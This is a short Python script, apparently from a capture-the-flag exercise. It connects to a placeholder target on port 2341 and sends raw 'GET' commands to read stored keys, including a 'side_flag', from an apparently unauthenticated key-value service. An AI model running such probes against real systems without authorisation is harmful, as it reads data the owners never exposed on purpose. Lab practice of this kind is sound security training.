import socket
T="<TARGET_IP>"
def q(cmd):
    s=socket.create_connection((T,2341),timeout=5); s.settimeout(5); s.sendall(cmd)
    import time; time.sleep(0.4); d=s.recv(4096); s.close(); return d.decode(errors="replace")
print("note =>",q(b"GET cypher:note\r\n"))
print("side_flag =>",q(b"GET cypher:side_flag\r\n"))
